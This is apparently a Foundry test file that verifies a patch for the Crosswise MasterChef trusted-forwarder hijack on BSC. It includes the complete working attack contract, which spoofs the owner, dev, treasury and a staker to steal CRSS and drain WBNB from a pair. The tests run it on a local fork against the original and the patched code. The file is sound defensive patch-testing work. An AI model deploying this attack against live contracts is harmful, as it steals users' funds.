// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Crosswise MasterChef trusted-forwarder hijack (BSC, May 2025).
//
// The fix (patch/fix.diff): setTrustedForwarder() gets the contract's existing onlyOwner
// modifier. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/MasterChef.sol) compiled with the on-chain contract's exact compiler settings
// (solc 0.6.12, optimizer 200 runs; the unpatched source reproduces the on-chain bytecode);
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// The attack contract is deployed with CREATE2: anvil_state.json already holds code at the
// test contract's first CREATE address (0x5615…b72f), which makes the original testExploit()
// hit CreateCollision.
//
// Run offline: _shared/run_poc.sh 2025-05-crosswise_exp --match-path test/crosswise_patch.sol -vv

address constant MASTER_CHEF = 0x70873211CB64c1D4EC027Ea63A399A7d07c4085B;
address constant CRSS_TOKEN = 0x99FEFBC5cA74cc740395D65D384EDD52Cb3088Bb;
address constant CRSS_WBNB_PAIR = 0xb5d85cA38a9CbE63156a02650884D92A6e736DDC;
address constant WBNB_TOKEN = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant SPOOFED_STAKER = 0xfD3002cE12D81c4e5F62B97F3c72f18122291A65;
address constant ORIGINAL_FORWARDER = 0xCC6B00b966b0A903e1F73cbCd845A8618c9603Ba;

interface IERC20Like {
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
}

interface IMasterChef {
    function owner() external view returns (address);
    function trustedForwarder() external view returns (address);
    function devAddress() external view returns (address);
    function treasuryAddress() external view returns (address);
    function setTrustedForwarder(address trustedForwarder) external;
    function set(uint256 pid, uint256 allocPoint, uint256 depositFeeBP, address strategy, bool withUpdate) external;
    function updatePool(uint256 pid) external;
    function setDevAddress(address devAddress) external;
    function setTreasuryAddress(address treasuryAddress) external;
    function poolInfo(uint256 pid)
        external
        view
        returns (address lpToken, uint256 allocPoint, uint256 lastRewardBlock, uint256 accCrssPerShare, uint256 depositFeeBP, address strategy);
    function userInfo(uint256 pid, address user)
        external
        view
        returns (uint256 amount, uint256 rewardDebt, uint256 crssRewardLockedUp, bool isVest, bool isAuto);
    function deposit(uint256 pid, uint256 amount, address referrer, bool isVest, bool isAuto) external;
}

interface IPairLike {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// The attack from test/crosswise_exp.sol (CrosswiseTrustedForwarderAttack), unchanged:
/// the whole exploit runs in the constructor.
contract CrosswiseTrustedForwarderAttack {
    address private immutable profitReceiver;

    constructor(address _profitReceiver) {
        profitReceiver = _profitReceiver;

        IMasterChef masterChef = IMasterChef(MASTER_CHEF);
        IERC20Like crss = IERC20Like(CRSS_TOKEN);

        address realOwner = masterChef.owner();
        masterChef.setTrustedForwarder(address(this));

        _callAs(
            realOwner,
            abi.encodeWithSelector(IMasterChef.set.selector, uint256(0), uint256(0), uint256(10_000), address(0), false)
        );

        masterChef.updatePool(0);

        address dev = masterChef.devAddress();
        _callAs(dev, abi.encodeWithSelector(IMasterChef.setDevAddress.selector, dev));

        address treasury = masterChef.treasuryAddress();
        _callAs(treasury, abi.encodeWithSelector(IMasterChef.setTreasuryAddress.selector, treasury));

        masterChef.userInfo(0, SPOOFED_STAKER);

        uint256 stakerBalance = crss.balanceOf(SPOOFED_STAKER);
        _callAs(
            SPOOFED_STAKER,
            abi.encodeWithSelector(IMasterChef.deposit.selector, uint256(0), stakerBalance, address(0), false, false)
        );

        IPairLike pair = IPairLike(CRSS_WBNB_PAIR);
        (uint112 reserve0, uint112 reserve1,) = pair.getReserves();
        uint256 crssInput = crss.balanceOf(CRSS_WBNB_PAIR) - uint256(reserve0);
        uint256 amountOut = _crosswiseAmountOut(crssInput, reserve0, reserve1);

        pair.swap(0, amountOut, profitReceiver, "");
    }

    function _callAs(address spoofedSender, bytes memory data) private {
        (bool ok,) = MASTER_CHEF.call(bytes.concat(data, bytes20(spoofedSender)));
        require(ok, "spoofed call failed");
    }

    function _crosswiseAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut)
        private
        pure
        returns (uint256)
    {
        uint256 amountInWithFee = amountIn * 998;
        return amountInWithFee * reserveOut / (reserveIn * 1000 + amountInWithFee);
    }
}

contract CrosswisePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x70873211cb64c1d4ec027ea63a399a7d07c4085b.hex";

    IMasterChef constant CHEF = IMasterChef(MASTER_CHEF);
    IERC20Like constant CRSS = IERC20Like(CRSS_TOKEN);
    IERC20Like constant WBNB = IERC20Like(WBNB_TOKEN);

    uint256 constant STAKER_CRSS = 10_320_972_557_081_805_631_006_556;
    uint256 constant PAIR_WBNB_BEFORE = 9_771_726_308_878_491_704;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 49_186_830);
        vm.label(MASTER_CHEF, "Crosswise MasterChef");
        vm.label(CRSS_TOKEN, "CRSS");
        vm.label(CRSS_WBNB_PAIR, "CRSS/WBNB Pair");
        vm.label(WBNB_TOKEN, "WBNB");
        vm.label(SPOOFED_STAKER, "Spoofed Staker");
    }

    function _applyPatch() internal {
        vm.etch(MASTER_CHEF, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    bytes32 constant SALT = keccak256("crosswise-patch");

    function _attack() internal {
        new CrosswiseTrustedForwarderAttack{salt: SALT}(address(this));
    }

    function _assertForkState() internal view {
        assertEq(CHEF.trustedForwarder(), ORIGINAL_FORWARDER);
        assertEq(CRSS.balanceOf(SPOOFED_STAKER), STAKER_CRSS);
        assertGe(CRSS.allowance(SPOOFED_STAKER, MASTER_CHEF), STAKER_CRSS);
        assertEq(WBNB.balanceOf(CRSS_WBNB_PAIR), PAIR_WBNB_BEFORE);
    }

    /// Control: on the original code the attack takes the staker's CRSS and 4.158 WBNB from the pair.
    function test_vulnerable_forwarderHijackDrainsPair() public {
        _assertForkState();
        _attack();

        emit log_named_decimal_uint("vulnerable: attacker WBNB", WBNB.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", WBNB.balanceOf(CRSS_WBNB_PAIR), 18);
        emit log_named_decimal_uint("vulnerable: staker CRSS after", CRSS.balanceOf(SPOOFED_STAKER), 18);
        assertEq(WBNB.balanceOf(address(this)), 4_158_211_071_044_910_965, "attacker profit");
        assertEq(WBNB.balanceOf(CRSS_WBNB_PAIR), 5_613_515_237_833_580_739, "pair drained");
        assertLe(CRSS.balanceOf(SPOOFED_STAKER), 1, "staker's CRSS taken");
    }

    /// The patched contract: the same attack reverts at setTrustedForwarder(); nothing moves.
    function test_patched_exploitBlocked() public {
        _assertForkState();
        _applyPatch();
        (,,,, uint256 feeBefore,) = CHEF.poolInfo(0);
        address devBefore = CHEF.devAddress();
        address treasuryBefore = CHEF.treasuryAddress();

        vm.expectRevert(bytes("caller is not the owner"));
        _attack();

        (,,,, uint256 feeAfter,) = CHEF.poolInfo(0);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: pair WBNB", WBNB.balanceOf(CRSS_WBNB_PAIR), 18);
        emit log_named_decimal_uint("patched: staker CRSS", CRSS.balanceOf(SPOOFED_STAKER), 18);
        assertEq(WBNB.balanceOf(address(this)), 0, "no profit");
        assertEq(WBNB.balanceOf(CRSS_WBNB_PAIR), PAIR_WBNB_BEFORE, "pair keeps its WBNB");
        assertEq(CRSS.balanceOf(SPOOFED_STAKER), STAKER_CRSS, "staker keeps its CRSS");
        assertEq(CHEF.trustedForwarder(), ORIGINAL_FORWARDER, "forwarder unchanged");
        assertEq(feeAfter, feeBefore, "pool 0 deposit fee unchanged");
        assertEq(CHEF.devAddress(), devBefore, "devAddress unchanged");
        assertEq(CHEF.treasuryAddress(), treasuryBefore, "treasuryAddress unchanged");
    }

    /// The owner can still rotate the forwarder; anyone else is rejected.
    function test_patched_ownerCanStillSetForwarder() public {
        _applyPatch();
        address newForwarder = makeAddr("newForwarder");

        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("caller is not the owner"));
        CHEF.setTrustedForwarder(newForwarder);
        assertEq(CHEF.trustedForwarder(), ORIGINAL_FORWARDER);

        vm.prank(CHEF.owner());
        CHEF.setTrustedForwarder(newForwarder);
        assertEq(CHEF.trustedForwarder(), newForwarder, "owner rotated the forwarder");
    }

    /// Honest use still works: the owner resets pool 0's deposit fee (100% at the fork block,
    /// left there by an earlier hijack) and a staker deposits CRSS for themself.
    function test_patched_stakerCanStillDeposit() public {
        _applyPatch();
        (, uint256 allocPoint,,,, address strategy) = CHEF.poolInfo(0);
        vm.prank(CHEF.owner());
        CHEF.set(0, allocPoint, 0, strategy, false);
        (,,,, uint256 feeBP,) = CHEF.poolInfo(0);
        assertEq(feeBP, 0, "owner reset the deposit fee");

        (uint256 stakedBefore,,,,) = CHEF.userInfo(0, SPOOFED_STAKER);
        uint256 chefBefore = CRSS.balanceOf(MASTER_CHEF);
        uint256 amount = 1_000 ether;

        vm.prank(SPOOFED_STAKER);
        CHEF.deposit(0, amount, address(0), false, false);

        (uint256 stakedAfter,,,,) = CHEF.userInfo(0, SPOOFED_STAKER);
        uint256 received = CRSS.balanceOf(MASTER_CHEF) - chefBefore;
        emit log_named_decimal_uint("CRSS received by the chef", received, 18);
        emit log_named_decimal_uint("staked CRSS credited", stakedAfter - stakedBefore, 18);
        // CRSS's balanceOf() can read 1 wei off (see the staker's 1-wei remainder in the control).
        assertEq(stakedAfter - stakedBefore, amount, "the whole 1000 CRSS is credited, no fee");
        assertApproxEqAbs(received, amount, 1, "1000 CRSS moved into the chef");
    }
}
